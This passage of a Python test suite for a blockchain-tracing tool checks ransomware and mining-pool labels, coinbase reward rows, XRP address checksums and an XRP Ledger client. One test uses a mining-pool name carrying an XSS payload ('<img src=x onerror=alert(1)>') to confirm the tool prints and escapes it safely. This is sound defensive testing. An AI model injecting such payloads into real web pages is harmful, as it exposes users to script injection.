    why230 = " ".join(CliRunner().invoke(cli230.app, ["labels", "why", BH_A]).output.split())
    check("labels why shows the family, the dataset, the study as upstream and the licence",
          "Ransomware: CryptoWall" in why230 and "bitcoinheist" in why230
          and "BitcoinHeist (Padua study)" in why230 and "CC BY 4.0" in why230, why230[-800:])
    cats230 = [c.get("category") for c in labels.risk_categories(BH_A)]
    check("an address with only a bitcoinheist label gets the ransomware risk category",
          "ransomware" in cats230 and labels.risk_score(BH_A) > 0, str(cats230))
    ICIJ_SEEN.clear()
    ICIJ_NEXT[:] = [requests224.ConnectionError("must not be asked")]
    plain230 = run230()
    check("a plain update-labels does not contact UCI and keeps the bitcoinheist labels",
          not ICIJ_SEEN and "BitcoinHeist" not in plain230
          and (bulk230.datasets().get("bitcoinheist") or {}).get("count") == 3, plain230[-300:])
    ICIJ_NEXT[:] = [requests224.ConnectionError("no route to host")]
    fail230 = run230("--bitcoinheist")
    check("a failed download prints the error and keeps the previous labels",
          "no route to host; kept the previous copy (3 addresses" in fail230
          and (bulk230.datasets().get("bitcoinheist") or {}).get("count") == 3, fail230[-400:])
    nodrop230 = CliRunner().invoke(cli230.app, ["update-labels", "--drop"])
    ICIJ_SEEN.clear()
    drop230 = run230("--bitcoinheist", "--drop")
    labels._KNOWN.clear()
    check("--drop alone is refused; --bitcoinheist --drop removes labels and dataset row and downloads nothing",
          nodrop230.exit_code == 2 and "only with --icij or --bitcoinheist" in nodrop230.output
          and "BitcoinHeist: deleted 3 stored ransomware addresses" in drop230 and not ICIJ_SEEN
          and "bitcoinheist" not in bulk230.datasets() and "Updating label database" not in drop230
          and not (labels.lookup(BH_A) or {}).get("name"), drop230)
finally:
    (bulk230.DB_PATH, bulk230.HIDDEN_PATH, bh230.requests.get, labels.update, domains230.update_all,
     icij230.refresh) = real230
    bulk230._reset()
    labels._KNOWN.clear()


section("231. mempool mining pools: payout labels, pools table, shared address skipped, failure keeps both (add-bitcoinheist-and-mining-pools 2.1)")
import json as json231
from chainrecon.labels import bulk as bulk231
dir231 = pathlib229.Path(tempfile.mkdtemp())
real231 = (bulk231.DB_PATH, bulk231.HIDDEN_PATH, labels.requests.get, list(labels.SOURCES))
bulk231.DB_PATH, bulk231.HIDDEN_PATH = dir231 / "bulk_labels.sqlite", dir231 / "hidden_labels.json"
bulk231._reset()
POOL_A = "1PzVut5X6Nx7Mv4JHHKPtVM9Jr9LJ4Rbry"
POOL_B = "3C9sAKXrBVpJVe3b738yik4LPHpPmceBgd"
POOL_SHARED = "1EMVSMe1VJUuqv7D7SFzctnVXk4KdjXATi"
POOLS_JSON = [
    {"id": 1, "name": "BlockFills", "addresses": [POOL_A, POOL_SHARED], "tags": ["/BlockfillsPool/"],
     "link": "https://www.blockfills.com/mining"},
    {"id": 2, "name": "ULTIMUSPOOL", "addresses": [POOL_B, POOL_SHARED, "mjP97q5BWtdpdsJLkEJvQWgLe9zw4MMVU6"],
     "tags": ["/ultimus/", ".*"], "link": "https://www.ultimuspool.com"},
    {"id": 3, "name": "Tagged <b>Only</b>", "addresses": [], "tags": ["/tagonly/"], "link": ""},
]
POOLS_NEXT = []


class PoolsResp:
    def __init__(self, text, status=200):
        self.text, self.status_code = text, status

    def raise_for_status(self):
        if self.status_code >= 400:
            raise requests224.HTTPError(f"{self.status_code}")


def pools_get(url, timeout=None, **kw):
    r = POOLS_NEXT.pop(0)
    if isinstance(r, Exception):
        raise r
    return r


labels.SOURCES[:] = [s for s in labels.SOURCES if s["dataset"] == "mempool-mining-pools"]
labels.requests.get = pools_get
try:
    POOLS_NEXT[:] = [PoolsResp(json231.dumps(POOLS_JSON))]
    res231 = labels.update()
    labels._KNOWN.clear()
    hit231 = labels.lookup(POOL_A) or {}
    pools231 = {p["id"]: p for p in bulk231.mining_pools()}
    check("payout addresses become weak miner labels; the pools are stored with their tags",
          res231[0][1] == 2 and "licence: MIT" in res231[0][3] and "3 pools" in res231[0][3]
          and hit231.get("name") == "BlockFills mining pool" and hit231.get("type") == "service"
          and set(pools231) == {1, 2, 3} and pools231[2]["tags"] == ["/ultimus/", ".*"]
          and pools231[1]["addresses"] == [POOL_A, POOL_SHARED], f"{res231} {hit231} {pools231}")
    check("an address under two pools gets no label and is counted; a testnet address is skipped",
          not (labels.lookup(POOL_SHARED) or {}).get("name", "").endswith("mining pool")
          and "skipped 1 addresses listed under two pools" in res231[0][3]
          and "skipped 1 that are not valid Bitcoin addresses" in res231[0][3], res231[0][3])
    why231 = " ".join(CliRunner().invoke(__import__("chainrecon.cli", fromlist=["app"]).app,
                                         ["labels", "why", POOL_A]).output.split())
    check("labels why names the dataset, licence and upstream, marked weak",
          "mempool-mining-pools" in why231 and "MIT" in why231 and "mempool/mining-pools" in why231, why231[-600:])
    for bad231 in (requests224.ConnectionError("no route to host"), PoolsResp("[]"), PoolsResp("{nope")):
        POOLS_NEXT[:] = [bad231]
        resb231 = labels.update()
        if resb231[0][2] is None:
            break
    labels._KNOWN.clear()
    check("a failed, empty or unreadable list keeps the previous labels and pools",
          resb231[0][2] is not None and len(bulk231.mining_pools()) == 3
          and (labels.lookup(POOL_A) or {}).get("name") == "BlockFills mining pool", str(resb231))
finally:
    bulk231.DB_PATH, bulk231.HIDDEN_PATH, labels.requests.get = real231[:3]
    labels.SOURCES[:] = real231[3]
    bulk231._reset()
    labels._KNOWN.clear()


section("232. Coinbase rows on Bitcoin: pool by literal tag, then payout address; stored pool, --offline, store v19 (add-bitcoinheist-and-mining-pools 2.2)")
import sqlite3 as sqlite232
from chainrecon.fetchers import bitcoin as btc232
from chainrecon.labels import bulk as bulk232
from chainrecon import store as store232
MINER232 = "bc1qar0srrr7xfkvy5l643lydnw9re59gtzzwf5mdq"
POOLS232 = [{"id": 1, "name": "BlockFills", "tags": ["/BlockfillsPool/"], "addresses": [POOL_A]},
            {"id": 2, "name": "ULTIMUSPOOL", "tags": [".*"], "addresses": [POOL_B]}]


def cb232(txid, script_text, outs, t=1700000000):
    return {"txid": txid, "status": {"block_time": t},
            "vin": [{"is_coinbase": True, "scriptsig": script_text.encode().hex(), "prevout": None}],
            "vout": [{"scriptpubkey_address": a, "value": v} for a, v in outs]}


TAGGED232 = cb232("aa" * 32, "\x03\x1b\x7f\x0c/blockfillspool/ mined", [(MINER232, 312500000)], 1700000300)
PAYOUT232 = cb232("bb" * 32, "nothing here", [(POOL_A, 100000000), (MINER232, 50000000)], 1700000200)
LITERAL232 = cb232("cc" * 32, "plain text", [(MINER232, 1000)], 1700000100)
DOTSTAR232 = cb232("dd" * 32, "x.*y", [(MINER232, 2000)], 1700000000)
OTHER232 = cb232("ee" * 32, "/BlockfillsPool/", [(POOL_A, 5000)], 1699999999)
check("a coinbase transaction is recognised; an ordinary one is not",
      btc232.is_coinbase(TAGGED232) and not btc232.is_coinbase({"vin": [{"prevout": {"scriptpubkey_address": POOL_A}}]}))
names232 = [btc232.coinbase_pool(tx, POOLS232) for tx in (TAGGED232, PAYOUT232, LITERAL232, DOTSTAR232)]
check("pool named by its tag (any case), then by a paid payout address, else empty; tag '.*' is literal text",
      names232 == ["BlockFills", "BlockFills", "", "ULTIMUSPOOL"], str(names232))
check("without stored pools a coinbase transaction names no pool", btc232.coinbase_pool(TAGGED232, []) == "")
dir232 = pathlib229.Path(tempfile.mkdtemp())
real232 = (bulk232.DB_PATH, bulk232.HIDDEN_PATH, btc232.raw_txs, store232.DB_PATH, chains.USE_STORE, chains.OFFLINE,
           btc232.transfers)
btc232.transfers = REAL_UTXO["transfers"]
bulk232.DB_PATH, bulk232.HIDDEN_PATH = dir232 / "bulk_labels.sqlite", dir232 / "hidden_labels.json"
bulk232._reset()
try:
    bulk232.replace_dataset({"dataset": "mempool-mining-pools", "title": "t", "source": "s", "source_kind": "community",
                             "url": "", "licence": "MIT", "imported_at": "2026-11-29"}, [], pools=POOLS232)
    btc232.raw_txs = lambda address, max_txs=500, chain="btc": [TAGGED232, PAYOUT232, LITERAL232, DOTSTAR232, OTHER232]
    rows232 = btc232.transfers(MINER232)
    cb_rows232 = [(r["from"], r["to"], round(r["value"], 8), r.get("kind"), r.get("pool")) for r in rows232]
    check("each coinbase paying the address is one incoming row from `coinbase` with its value and pool; "
          "one not paying it gives none",
          cb_rows232 == [("coinbase", MINER232, 3.125, "coinbase", "BlockFills"),
                         ("coinbase", MINER232, 0.5, "coinbase", "BlockFills"),
                         ("coinbase", MINER232, 0.00001, "coinbase", ""),
                         ("coinbase", MINER232, 0.00002, "coinbase", "ULTIMUSPOOL")], str(cb_rows232))
    store232.DB_PATH = dir232 / "transfers.sqlite"
    chains.USE_STORE = True
    store232.save("btc", MINER232, rows232)
    chains.OFFLINE = True
    off232 = [(r.get("kind"), r.get("pool")) for r in chains.transfers(MINER232, "btc")]
    chains.OFFLINE = False
    check("--offline reads the stored rows with the same kind and pool",
          off232 == [("coinbase", "BlockFills"), ("coinbase", "BlockFills"), ("coinbase", ""),
                     ("coinbase", "ULTIMUSPOOL")], str(off232))
    old232 = dir232 / "old.sqlite"
    c232 = sqlite232.connect(old232)
    c232.executescript(
        "CREATE TABLE transfers (id TEXT PRIMARY KEY, chain TEXT NOT NULL, tx_hash TEXT, from_addr TEXT, to_addr TEXT,"
        " value REAL, symbol TEXT, contract TEXT, ts INTEGER, fee_share REAL, memo TEXT, kind TEXT, internal INTEGER,"
        " coinjoin TEXT, confidence TEXT, denomination INTEGER);"
        "CREATE TABLE fetched (chain TEXT, address TEXT, asset TEXT, fetched_at INTEGER, PRIMARY KEY (chain,address,asset));"
        "INSERT INTO transfers (id, chain, from_addr, to_addr, value) VALUES ('b','btc','x','y',1),('e','eth','x','y',1);"
        "INSERT INTO fetched VALUES ('btc','y','',5),('eth','y','',6); PRAGMA user_version=18;")
    c232.commit(); c232.close()
    store232.DB_PATH = old232
    c232 = store232._conn()
    left232 = c232.execute("SELECT chain FROM transfers").fetchall()
    fetched232 = c232.execute("SELECT chain FROM fetched").fetchall()
    cols232 = [r[1] for r in c232.execute("PRAGMA table_info(transfers)")]
    ver232 = c232.execute("PRAGMA user_version").fetchone()[0]
    c232.close()
    check("v18 → v19: a pool column, Bitcoin rows and fetch marks dropped so they are read again, others kept",
          ver232 >= 19 and "pool" in cols232 and left232 == [("eth",)] and fetched232 == [("eth",)],
          str((ver232, left232, fetched232)))
finally:
    (bulk232.DB_PATH, bulk232.HIDDEN_PATH, btc232.raw_txs, store232.DB_PATH, chains.USE_STORE,
     chains.OFFLINE, btc232.transfers) = real232
    bulk232._reset()


section("233. Coinbase rows are not payments: no counterparty, funder says newly mined, verify reconciles (add-bitcoinheist-and-mining-pools 2.3)")
from chainrecon import heuristics as heur233, steptrace as st233, offramp as off233, assess as as233, prices as prices233
import chainrecon.cli as cli233
from chainrecon.labels import bulk as bulk233
from chainrecon import store as store233
from chainrecon.fetchers import bitcoin as btc233
PAY233 = {"txid": "ff" * 32, "status": {"block_time": 1700000400},
          "vin": [{"prevout": {"scriptpubkey_address": MINER232, "value": 312500000}}],
          "vout": [{"scriptpubkey_address": POOL_B, "value": 100000000},
                   {"scriptpubkey_address": MINER232, "value": 212499000}]}
H233 = [PAY233, TAGGED232]
check("is_payment: a CoinJoin round and a block reward are not payments; a plain row is",
      not heur233.is_payment({"kind": "coinjoin"}) and not heur233.is_payment({"kind": "coinbase"})
      and heur233.is_payment({}) and heur233.is_payment({"kind": None}))
dir233 = pathlib229.Path(tempfile.mkdtemp())
real233 = (bulk233.DB_PATH, bulk233.HIDDEN_PATH, btc233.raw_txs, btc233.transfers, btc233.stats, btc233.balance,
           btc233.change, store233.DB_PATH, chains.USE_STORE, chains.OFFLINE, prices233.native_price)
bulk233.DB_PATH, bulk233.HIDDEN_PATH = dir233 / "bulk_labels.sqlite", dir233 / "hidden_labels.json"
bulk233._reset()
try:
    bulk233.replace_dataset({"dataset": "mempool-mining-pools", "title": "t", "source": "s", "source_kind": "community",
                             "url": "", "licence": "MIT", "imported_at": "2026-11-29"}, [], pools=POOLS232)
    btc233.transfers, btc233.change = REAL_UTXO["transfers"], REAL_UTXO["change"]
    btc233.raw_txs = lambda address, max_txs=500, chain="btc": H233 if address == MINER232 else []
    btc233.stats = lambda address, chain="btc": {"received": 5.24999, "sent": 3.125, "balance": 2.12499,
                                                 "tx_count": 2, "funded_outputs": 2}
    btc233.balance = lambda address, chain="btc": 2.12499
    prices233.native_price = lambda chain: None
    store233.DB_PATH = dir233 / "transfers.sqlite"
    chains.USE_STORE, chains.OFFLINE = True, False
    rows233 = chains.transfers(MINER232, "btc")
    check("the history holds the block reward and the payment",
          sorted(((r["from"], r.get("kind") or "") for r in rows233), key=str) == [(MINER232, ""), ("coinbase", "coinbase")],
          str(rows233))
    ann233 = st233.classify(st233.annotate(rows233, MINER232, "btc"), "btc")
    cps233 = [g["counterparty"] for g in st233.groups(ann233)]
    check("step trace: no counterparty group named coinbase; the paid address is one",
          "coinbase" not in cps233 and POOL_B in cps233, str(cps233))
    asr233 = as233.assess(MINER232, "btc")
    check("assessment and off-ramp check never name coinbase",
          "coinbase" not in json231.dumps(asr233.get("signals", []), default=str)
          and "coinbase" not in json231.dumps(off233.detect(MINER232, "btc"), default=str), str(asr233)[:400])
    prof233 = " ".join(CliRunner().invoke(cli233.app, ["profile", MINER232, "--chain", "btc"]).output.split())
    check("profile lists no counterparty named coinbase", " coinbase " not in f" {prof233} ".replace("Block reward", ""),
          prof233[-600:])
    fun233 = " ".join(CliRunner().invoke(cli233.app, ["funder", MINER232, "--chain", "btc"]).output.split())
    check("funder prints newly mined coins with the pool and names no funder address",
          "newly mined coins (block reward, BlockFills)" in fun233 and "funded by" not in fun233
          and "the trail starts here" in fun233 and "Heuristic (first-funder)" not in fun233, fun233)
    page233 = (pathlib229.Path(cli233.__file__).parent / "web" / "index.html").read_text(encoding="utf-8")
    check("the web funder card names a block reward instead of a funder",
          "kv('◀ newly mined',`${esc('block reward, '+(x.pool||'unknown miner'))}" in page233)
    hops233 = __import__("chainrecon.funder", fromlist=["x"]).funding_chain(MINER232, "btc")
    check("the funding chain has one hop: coinbase, its pool, terminal, no funder",
          len(hops233) == 1 and hops233[0]["coinbase"] and hops233[0]["pool"] == "BlockFills"
          and hops233[0]["funder"] == "" and hops233[0]["terminal"], str(hops233))
    ff233 = __import__("chainrecon.funder", fromlist=["x"]).first_funder(MINER232, "btc")
    check("first_funder without `mined` skips the block reward as before", ff233 is None, str(ff233))
    ver233 = __import__("chainrecon.verify", fromlist=["x"]).reconcile(MINER232, "btc")
    check("verify counts the block reward as received and reconciles",
          ver233["status"] == "verified" and abs(ver233["computed_received"] - 3.125) < 1e-9,
          str({k: ver233.get(k) for k in ("status", "computed_received", "chain_received", "notes")}))
finally:
    (bulk233.DB_PATH, bulk233.HIDDEN_PATH, btc233.raw_txs, btc233.transfers, btc233.stats, btc233.balance,
     btc233.change, store233.DB_PATH, chains.USE_STORE, chains.OFFLINE, prices233.native_price) = real233
    bulk233._reset()


section("234. Block rewards shown: profile, /api/transfers, side panel; pool name as text (add-bitcoinheist-and-mining-pools 2.4)")
import chainrecon.webapp as web234
from chainrecon import render as render234
dir234 = pathlib229.Path(tempfile.mkdtemp())
real234 = (bulk233.DB_PATH, bulk233.HIDDEN_PATH, btc233.raw_txs, btc233.transfers, btc233.stats, btc233.balance,
           btc233.change, store233.DB_PATH, chains.USE_STORE, chains.OFFLINE, prices233.native_price)
bulk233.DB_PATH, bulk233.HIDDEN_PATH = dir234 / "bulk_labels.sqlite", dir234 / "hidden_labels.json"
bulk233._reset()
HOSTILE234 = "[bold]Evil[/bold] <img src=x onerror=alert(1)>"
try:
    bulk233.replace_dataset({"dataset": "mempool-mining-pools", "title": "t", "source": "s", "source_kind": "community",
                             "url": "", "licence": "MIT", "imported_at": "2026-11-29"}, [],
                            pools=POOLS232 + [{"id": 9, "name": HOSTILE234, "tags": ["/evil/"], "addresses": []}])
    EVIL234 = cb232("99" * 32, "/evil/", [(MINER232, 1000000)], 1700000350)
    btc233.transfers, btc233.change = REAL_UTXO["transfers"], REAL_UTXO["change"]
    btc233.raw_txs = lambda address, max_txs=500, chain="btc": (H233 + [EVIL234]) if address == MINER232 else []
    btc233.balance = lambda address, chain="btc": 2.13499
    prices233.native_price = lambda chain: None
    store233.DB_PATH = dir234 / "transfers.sqlite"
    chains.USE_STORE, chains.OFFLINE = True, False
    prof234 = " ".join(CliRunner().invoke(cli233.app, ["profile", MINER232, "--chain", "btc"]).output.split())
    check("profile shows the block rewards per pool, the hostile pool name printed literally",
          "Block reward (BlockFills): 1, total 3.12500000 BTC" in prof234
          and "Block reward ([bold]Evil[/bold] <img src=x" in prof234
          and "onerror=alert(1)>): 1, total 0.01000000 BTC" in prof234,
          prof234[:900])
    cli234 = web234.create_app().test_client()
    g234 = cli234.get(f"/api/transfers?address={MINER232}&chain=btc")
    rows234 = (g234.get_json() or {}).get("rows") or []
    cb234 = sorted([r for r in rows234 if r.get("kind") == "coinbase"], key=lambda r: r["timestamp"])
    check("/api/transfers rows carry kind coinbase, from coinbase, the pool and the shown text; no counterparty",
          g234.status_code == 200 and len(cb234) == 2
          and cb234[0]["from"] == "coinbase" and cb234[0]["pool"] == "BlockFills"
          and cb234[0]["block_reward"] == "Block reward (BlockFills)" and cb234[0]["counterparty"] == ""
          and cb234[0]["cp_label"] is None and cb234[1]["pool"] == HOSTILE234, str(rows234)[:800])
    gg234 = (cli234.get(f"/api/transfers?address={MINER232}&chain=btc&view=counterparty").get_json() or {})
    check("the counterparty view has no group for block rewards",
          all(g["counterparty"] not in ("", "coinbase") for g in gg234.get("groups") or []), str(gg234)[:400])
    page234 = cli234.get("/").get_data(as_text=True)
    check("the side panel shows a block reward as escaped text, not a clickable counterparty",
          "x.kind==='coinbase'?`<span class=\"muted\">${esc(x.block_reward||'Block reward')}</span>`" in page234)
    check("the shown text keeps a pool name as plain text and names an unknown miner",
          render234.block_reward_text("") == "Block reward (unknown miner)"
          and render234.block_reward_text("A\x07\x00B") == "Block reward (AB)")
finally:
    (bulk233.DB_PATH, bulk233.HIDDEN_PATH, btc233.raw_txs, btc233.transfers, btc233.stats, btc233.balance,
     btc233.change, store233.DB_PATH, chains.USE_STORE, chains.OFFLINE, prices233.native_price) = real234
    bulk233._reset()


section("235. XRP addresses: classic checksum, X-address with and without tag, test net refused (add-xrp-chain 1.1)")
from chainrecon import addresses as addr235
check("classic r… addresses with a valid checksum are accepted",
      addr235.validate("rGWrZyQqhTp9Xu7G5Pkayo7bXjH4k4QYpf", "xrp")[0]
      and addr235.validate("rEb8TK3gBgk5auZkwc6sHnwrGVJH8DuaLh", "xrp")[0]
      and addr235.validate("rrrrrrrrrrrrrrrrrrrrrhoLvTp", "xrp")[0])
bad235 = addr235.validate("rEb8TK3gBgk5auZkwc6sHnwrGVJH8DuaLj", "xrp")
check("one changed character is refused with 'bad checksum'", not bad235[0] and "bad checksum" in bad235[1], bad235[1])
check("a Bitcoin-alphabet character (0, l, I, O) or a wrong first letter is refused",
      not addr235.validate("rEb8TK3gBgk5auZkwc6sHnwrGVJH8DuaL0", "xrp")[0]
      and not addr235.validate("1Eb8TK3gBgk5auZkwc6sHnwrGVJH8DuaLh", "xrp")[0])
check("XLS-5d vectors: rGWrZy… is XVLhHMPHU98es4dbozjVtdWzVrDjtV5fdx1mHp98tDMoQXb untagged, …8xvjGQTYPiAx6gwDC with tag 1",
      addr235.xrp_xaddress("rGWrZyQqhTp9Xu7G5Pkayo7bXjH4k4QYpf") == "XVLhHMPHU98es4dbozjVtdWzVrDjtV5fdx1mHp98tDMoQXb"
      and addr235.xrp_xaddress("rGWrZyQqhTp9Xu7G5Pkayo7bXjH4k4QYpf", 1) == "XVLhHMPHU98es4dbozjVtdWzVrDjtV8xvjGQTYPiAx6gwDC")
x235 = addr235.xrp_xaddress("rEb8TK3gBgk5auZkwc6sHnwrGVJH8DuaLh", 568854578)
check("an X-address decodes to its classic address and destination tag",
      addr235.xrp_xaddress_decode(x235) == ("rEb8TK3gBgk5auZkwc6sHnwrGVJH8DuaLh", 568854578)
      and addr235.xrp_split(x235) == ("rEb8TK3gBgk5auZkwc6sHnwrGVJH8DuaLh", 568854578)
      and addr235.xrp_split("rEb8TK3gBgk5auZkwc6sHnwrGVJH8DuaLh") == ("rEb8TK3gBgk5auZkwc6sHnwrGVJH8DuaLh", None)
      and "destination tag 568854578" in addr235.validate(x235, "xrp")[1], str(x235))
# the same account and tag with the test-net prefix 0x04 0x93
p235 = b"\x04\x93" + addr235._xrp_decode("rEb8TK3gBgk5auZkwc6sHnwrGVJH8DuaLh")[1:] + b"\x01" + (7).to_bytes(8, "little")
t235 = addr235._xrp_encode(p235)
check("a test-net X-address is refused", t235.startswith("T") and not addr235.validate(t235, "xrp")[0]
      and addr235.xrp_xaddress_decode(t235) is None, t235)
check("an X-address with one changed character is refused",
      not addr235.validate(x235[:-1] + ("a" if x235[-1] != "a" else "b"), "xrp")[0])


section("236. XRP Ledger JSON-RPC: balance, not found, error codes, 503, marker paging, page cap, endpoint secret redacted (add-xrp-chain 1.2)")
import os as os236
import requests as requests236
from chainrecon.fetchers import xrpl as xrpl236, http as http236
real236 = http236.request_json
env236 = os236.environ.get("CHAINRECON_XRPL_URL")
CALLS236 = []
EXCH236 = "rEb8TK3gBgk5auZkwc6sHnwrGVJH8DuaLh"


def fake236(answers):
    def f(url, params=None, *, body=None, cache_key=None, ttl=3600, retries=3, timeout=30, headers=None, cache=True):
        CALLS236.append((url, body))
        a = answers(body["method"], body["params"][0])
        if isinstance(a, Exception):
            raise a
        return a
    return f


try:
    os236.environ.pop("CHAINRECON_XRPL_URL", None)
    http236.request_json = fake236(lambda m, p: {"result": {
        "account_data": {"Account": EXCH236, "Balance": "18500070309"},
        "account_flags": {"requireDestinationTag": True}, "validated": True, "status": "success"}})
    b236 = xrpl236.balance(EXCH236)
    check("balance is drops / 1,000,000 from the validated ledger, asked of xrplcluster.com with api_version 2",
          b236 == 18500.070309 and CALLS236[-1][0] == "https://xrplcluster.com/"
          and CALLS236[-1][1]["params"][0]["ledger_index"] == "validated"
          and CALLS236[-1][1]["params"][0]["api_version"] == 2, str((b236, CALLS236[-1])))
    check("requireDestinationTag is read from account_flags", xrpl236.requires_tag(EXCH236) is True)
    http236.request_json = fake236(lambda m, p: {"result": {"error": "actNotFound", "status": "error",
                                                            "account": p["account"]}})
    try:
        xrpl236.balance("rrrrrrrrrrrrrrrrrrrrrhoLvTp")
        nf236 = "no error"
    except xrpl236.XrplNotFound as e:
        nf236 = str(e)
    check("actNotFound says the account does not exist, not 0 XRP",
          "does not exist on the XRP Ledger (never funded, or deleted)" in nf236
          and xrpl236.requires_tag("rrrrrrrrrrrrrrrrrrrrrhoLvTp") is None, nf236)
    http236.request_json = fake236(lambda m, p: {"result": {"error": "tooBusy", "status": "error",
                                                            "error_message": "The server is too busy"}})
    try:
        xrpl236.account_tx(EXCH236)
        e236 = "no error"
    except xrpl236.XrplError as e:
        e236 = str(e)
    check("another error code is an error with the code, never an empty history",
          "XRP Ledger error tooBusy" in e236 and "too busy" in e236, e236)
    http236.request_json = fake236(lambda m, p: requests236.HTTPError("503 Server Error for url: https://xrplcluster.com/"))
    try:
        xrpl236.balance(EXCH236)
        e236 = "no error"
    except xrpl236.XrplError as e:
        e236 = str(e)
    check("HTTP 503 is an XRP Ledger request error", "XRP Ledger request failed" in e236 and "503" in e236, e236)

    def pages236(m, p):
        n = {None: 0, "m1": 1, "m2": 2}[p.get("marker")]
        txs = [{"hash": f"{n}{i:063X}", "validated": True, "tx_json": {}, "meta": {}} for i in range(3)]
        txs.append({"hash": "UNVALIDATED", "validated": False})
        return {"result": {"transactions": txs, "marker": {0: "m1", 1: "m2", 2: None}[n]}}
    CALLS236.clear()
    http236.request_json = fake236(pages236)
    all236, more236 = xrpl236.account_tx(EXCH236, pages=5)
    check("markers are followed to the end; unvalidated rows are dropped",
          len(all236) == 9 and more236 is False and len(CALLS236) == 3
          and CALLS236[1][1]["params"][0]["marker"] == "m1" and CALLS236[0][1]["params"][0]["limit"] == 1000
          and CALLS236[0][1]["params"][0]["forward"] is False, str(len(all236)))
    CALLS236.clear()
    cap236, more236 = xrpl236.account_tx(EXCH236, pages=2, ledger_min=108000001)
    check("the page cap stops the read and says more history exists; ledger_index_min is passed",
          len(cap236) == 6 and more236 is True and len(CALLS236) == 2
          and CALLS236[0][1]["params"][0]["ledger_index_min"] == 108000001, str((len(cap236), more236)))
    os236.environ["CHAINRECON_XRPL_URL"] = "https://node.example/k3y-s3cret-path?token=abcdef123"
    CALLS236.clear()
    http236.request_json = fake236(lambda m, p: requests236.ConnectionError(
        "HTTPSConnectionPool(host='node.example'): Max retries exceeded with url: /k3y-s3cret-path?token=abcdef123"))
    try:
        xrpl236.balance(EXCH236)
        e236 = "no error"
    except xrpl236.XrplError as e:
        e236 = str(e)
    check("CHAINRECON_XRPL_URL replaces the default host and its path and query never appear in error text",
          CALLS236[-1][0] == "https://node.example/k3y-s3cret-path?token=abcdef123"
          and "k3y-s3cret" not in e236 and "abcdef123" not in e236 and "***" in e236, e236)
finally:
    http236.request_json = real236
    if env236 is None:
        os236.environ.pop("CHAINRECON_XRPL_URL", None)
    else:
        os236.environ["CHAINRECON_XRPL_URL"] = env236


print("\n" + "=" * 72)
print(f"RESULT: {len(PASSED)} passed, {len(FAILED)} failed")
print("=" * 72)

if FAILED:
    for f in FAILED:
        print(f"  failed: {f}")
    sys.exit(1)
print("Everything described in this session behaves as claimed.")
